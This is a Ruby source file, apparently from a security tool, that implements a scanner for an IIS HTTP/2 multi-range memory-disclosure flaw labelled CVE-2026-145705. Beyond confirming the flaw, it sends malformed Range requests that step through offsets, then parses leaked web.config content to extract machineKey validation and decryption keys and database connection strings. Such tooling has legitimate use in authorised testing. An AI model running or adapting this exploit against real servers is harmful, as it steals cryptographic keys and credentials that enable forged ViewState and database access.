# frozen_string_literal: true

require "Vexora/command"
require "Vexora/http"

module Vexora
  module Ii2bleed
    # Parsed HTTP response used by the IIS2Bleed scanner.
    Response = Struct.new(:status, :headers, :body, :http_version, keyword_init: true) do
      def header(name)
        headers[name.to_s.downcase]
      end
    end

    # Minimal GET transport backed by curl's HTTP/2 support. Tests inject their
    # own transport object with the same #get signature.
    class CurlTransport
      USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " \
                   "(KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"

      def get(url, headers: {}, timeout: 10, proxy: nil)
        argv = [
          "curl", "--silent", "--show-error", "--insecure", "--http2",
          "--max-time", timeout.to_s, "--dump-header", "-",
          "--header", "User-Agent: #{USER_AGENT}",
          "--header", "Accept: */*"
        ]
        headers.each { |name, value| argv.concat(["--header", "#{name}: #{value}"]) }
        argv.concat(["--proxy", proxy]) if proxy && !proxy.to_s.empty?
        argv << url

        result = Vexora::Command.run(argv, timeout: timeout + 5)
        return nil unless result.success?

        self.class.parse(result.stdout)
      end

      def self.parse(output)
        rest = output.to_s
        loop do
          separator = rest.index("\r\n\r\n")
          separator_length = 4
          if separator.nil?
            separator = rest.index("\n\n")
            separator_length = 2
          end
          return nil if separator.nil?

          head = rest[0...separator]
          body = rest[(separator + separator_length)..].to_s
          lines = head.split(/\r?\n/)
          status_line = lines.first.to_s

          if status_line.match?(%r{\AHTTP/1\.\d\s+200\b}i) && body.start_with?("HTTP/")
            rest = body
            next
          end

          match = status_line.match(%r{\AHTTP/([\d.]+)\s+(\d{3})})
          return nil unless match

          headers = {}
          lines.drop(1).each do |line|
            name, value = line.split(":", 2)
            next unless value

            key = name.strip.downcase
            headers[key] = headers.key?(key) ? "#{headers[key]}, #{value.strip}" : value.strip
          end

          return Response.new(
            status: match[2].to_i,
            headers: headers,
            body: body,
            http_version: "HTTP/#{match[1]}"
          )
        end
      end
    end

    # Probes IIS over HTTP/2 with malformed multi-range requests. A wrapped
    # Content-Range marker confirms CVE-2026-145705; any leaked web.config
    # content is parsed into machineKey, pages, compilation and
    # connectionStrings evidence. All requests are GET-only.
    class Scanner
      MITRE = %w[T1595.002 T1552.001].freeze

      def initialize(target, static_file: "/favicon.ico", leak_path: "/WEB~1.CON",
                     step: 512, max_steps: 64, proxy: nil, timeout: 10, transport: nil)
        @base = Vexora::HTTP.normalize(target).sub(%r{/\z}, "")
        @static_file = normalize_path(static_file, "/favicon.ico")
        @leak_path = normalize_path(leak_path, "/WEB~1.CON")
        @step = [step.to_i, 1].max
        @max_steps = [max_steps.to_i, 1].max
        @proxy = proxy.to_s.strip.empty? ? nil : proxy.to_s.strip
        @timeout = timeout.to_i
        @transport = transport || CurlTransport.new
      end

      def scan
        probe = request(static_url)
        return base_result.merge(error: "Failed to retrieve static file #{@static_file}") unless probe

        http2 = probe.http_version.to_s.start_with?("HTTP/2")
        content_length = response_length(probe)
        result = base_result.merge(
          http2: http2,
          http_version: probe.http_version,
          server: probe.header("server"),
          content_length: content_length
        )

        return result.merge(note: "Target did not negotiate HTTP/2") unless http2

        return result.merge(note: "Static file returned HTTP #{probe.status}") if probe.status != 200

        return result.merge(error: "Could not determine static file length") if content_length <= 0

        request(leak_url)
        request(leak_url)

        scan_result = probe_ranges(content_length, result)
        finalize(scan_result)
      rescue StandardError => e
        base_result.merge(error: "IIS2Bleed probe failed: #{e.message}")
      end

      private

      def normalize_path(value, default)
        path = value.to_s.strip
        path = default if path.empty?
        path.start_with?("/") ? path : "/#{path}"
      end

      def static_url
        "#{@base}#{@static_file}"
      end

      def leak_url
        "#{@base}#{@leak_path}"
      end

      def request(url, headers = {})
        @transport.get(url, headers: headers, timeout: @timeout, proxy: @proxy)
      end

      def response_length(response)
        length = response.header("content-length")
        return length.to_i unless length.nil? || length.to_s.strip.empty?

        response.body.to_s.bytesize
      end

      def probe_ranges(content_length, result)
        offset = content_length
        attempts = 0
        state = result.merge(vulnerable: false, attempts: 0, machine_key: nil, pages: nil,
                             compilation: nil, connection_strings: nil, note: nil)

        while offset.positive? && attempts < @max_steps
          offset -= @step
          offset = 0 if offset.negative?
          attempts += 1
          range = "bytes=#{content_length}-,#{offset}-"
          response = request(static_url, "Range" => range)
          state[:attempts] = attempts

          unless response
            state[:note] = "Request failed at offset #{offset}"
            break
          end

          if response.status != 206
            state[:note] = "Server returned HTTP #{response.status} for multi-range request"
            break
          end

          content_type = response.header("content-type").to_s.downcase
          unless content_type.start_with?("multipart/byteranges")
            state[:note] = "Response was not multipart/byteranges"
            break
          end

          body = response.body.to_s.dup.force_encoding("UTF-8").scrub
          unless wrapped_range?(body, offset, content_length)
            state[:note] = "No wrapped Content-Range marker at offset #{offset}"
            break
          end

          state[:vulnerable] = true
          state[:offset] = offset
          state[:content_range] = "bytes #{offset}-#{offset - 2}/#{content_length}"
          parse_config(body, state)
          break if state[:machine_key] || state[:connection_strings]
        end

        state
      end

      def wrapped_range?(body, offset, content_length)
        body.match?(%r{Content-Range:\s*bytes\s+#{offset}-#{offset - 2}/#{content_length}\b}i)
      end

      def parse_config(body, state)
        machine_key = parse_machine_key(body)
        state[:machine_key] = machine_key if machine_key
        state[:pages] = parse_pages(body)
        state[:compilation] = parse_compilation(body)
        connection_strings = parse_connection_strings(body)
        state[:connection_strings] = connection_strings if connection_strings
      end

      def parse_machine_key(body)
        tag = body[%r{<machineKey\b[^>]*/?>}i]
        return nil unless tag

        attrs = attributes(tag)
        {
          validation: fetch_attr(attrs, "validation"),
          validation_key: fetch_attr(attrs, "validationKey"),
          decryption: fetch_attr(attrs, "decryption"),
          decryption_key: fetch_attr(attrs, "decryptionKey")
        }
      end

      def parse_pages(body)
        body.scan(/<pages\b[^>]*>/i).each do |tag|
          attrs = attributes(tag)
          if fetch_attr(attrs, "enableViewStateMac") || fetch_attr(attrs, "viewStateEncryptionMode")
            return {
              validate_request: fetch_attr(attrs, "validateRequest"),
              enable_view_state_mac: fetch_attr(attrs, "enableViewStateMac"),
              enable_event_validation: fetch_attr(attrs, "enableEventValidation"),
              view_state_encryption_mode: fetch_attr(attrs, "viewStateEncryptionMode")
            }
          end
        end
        nil
      end

      def parse_compilation(body)
        tag = body[/<compilation\b[^>]*>/i]
        return nil unless tag

        attrs = attributes(tag)
        {
          strict: fetch_attr(attrs, "strict"),
          target_framework: fetch_attr(attrs, "targetFramework"),
          temp_directory: fetch_attr(attrs, "tempDirectory")
        }
      end

      def parse_connection_strings(body)
        match = body.match(%r{<connectionStrings\b[^>]*>.*?</connectionStrings>}im)
        match && match[0].strip
      end

      def attributes(tag)
        tag.scan(/([\w:]+)\s*=\s*["']([^"']*)["']/).each_with_object({}) do |(name, value), acc|
          acc[name] = value
        end
      end

      def fetch_attr(attrs, name)
        pair = attrs.find { |key, _value| key.casecmp(name).zero? }
        pair && pair[1]
      end

      def finalize(result)
        findings = build_findings(result)
        result[:findings] = findings
        result[:summary] = {
          total: findings.size,
          by_severity: findings.each_with_object(Hash.new(0)) do |finding, acc|
            acc[finding[:severity]] += 1
          end
        }
        result
      end

      def build_findings(result)
        findings = []
        if result[:vulnerable]
          findings << finding(
            "iis2bleed_memory_disclosure", "high",
            "IIS2Bleed (CVE-2026-145705): HTTP/2 multi-range response returned a wrapped " \
            "Content-Range marker (#{result[:content_range]})",
            content_range: result[:content_range], offset: result[:offset]
          )
        end
        if result[:machine_key]
          findings << finding(
            "iis2bleed_machine_key_exposed", "high",
            "web.config machineKey leaked via IIS2Bleed; rotate validationKey/decryptionKey immediately",
            machine_key: result[:machine_key]
          )
        end
        if result[:connection_strings]
          findings << finding(
            "iis2bleed_connection_strings_exposed", "high",
            "web.config connectionStrings leaked via IIS2Bleed",
            connection_strings: result[:connection_strings]
          )
        end
        findings
      end

      def finding(type, severity, description, extra = {})
        {
          type: type,
          category: "ii2bleed",
          severity: severity,
          description: description
        }.merge(extra).merge(mitre: Vexora::Mitre.techniques(MITRE))
      end

      def base_result
        {
          url: @base,
          static_file: @static_file,
          leak_path: @leak_path,
          http2: false,
          vulnerable: false,
          http_version: nil,
          server: nil,
          content_length: nil,
          attempts: 0,
          machine_key: nil,
          pages: nil,
          compilation: nil,
          connection_strings: nil,
          findings: [],
          summary: { total: 0, by_severity: {} },
          mitre: Vexora::Mitre.techniques(MITRE)
        }
      end
    end
  end
end
